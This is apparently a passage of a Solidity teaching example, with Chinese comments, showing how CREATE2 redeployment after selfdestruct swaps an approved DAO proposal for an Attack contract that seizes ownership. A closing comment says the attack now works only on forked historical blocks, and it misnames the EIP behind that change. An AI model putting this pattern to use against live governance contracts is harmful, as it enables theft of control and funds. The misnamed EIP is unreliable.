contract Attack {
    event Log(string message);

    address public owner;

    function executeProposal() external {
        emit Log("Executed code not approved by DAO :)");
        // 将DAO的owner设置为攻击者
        owner = msg.sender;
    }
}

contract DeployerDeployer {
    event Log(address addr);

    // 使用Create2部署 Deployer合约
    function deploy() external {
        bytes32 salt = keccak256(abi.encode(uint256(123)));
        address addr = address(new Deployer{salt: salt}());
        emit Log(addr);
    }
}

contract Deployer {
    event Log(address addr);

    // 使用Create部署 deployProposal合约
    function deployProposal() external {
        address addr = address(new Proposal());
        emit Log(addr);
    }

    // 使用Create部署 deployAttack合约
    function deployAttack() external {
        address addr = address(new Attack());
        emit Log(addr);
    }

    function Kill() external {
        // 自毁并将所有的ether发送至黑洞地址
        selfdestruct(payable(address(0)));
    }
}

/* 在Cancun-Deneb 升级（2023年）之后，发布了EIP-4758: 废除SELFDESTRUCT
    contract SelfDestructChange {
        // 旧行为：完全销毁合约
        function oldSelfDestruct() external {
            // 1. 删除代码
            // 2. 清空存储
            // 3. 转移余额
            // 4. 重置nonce
            selfdestruct(payable(msg.sender));
        }
        
        // 新行为：仅转移余额
        function newSelfDestruct() external {
            // 仅：
            // 1. 转移余额到指定地址
            // 合约代码、存储、nonce都保留
            // 地址无法重用
            selfdestruct(payable(msg.sender));
        }
    }
总结：所以上述的漏洞已经无法在主网实现，只能通过分叉到历史区块进行测试
*/
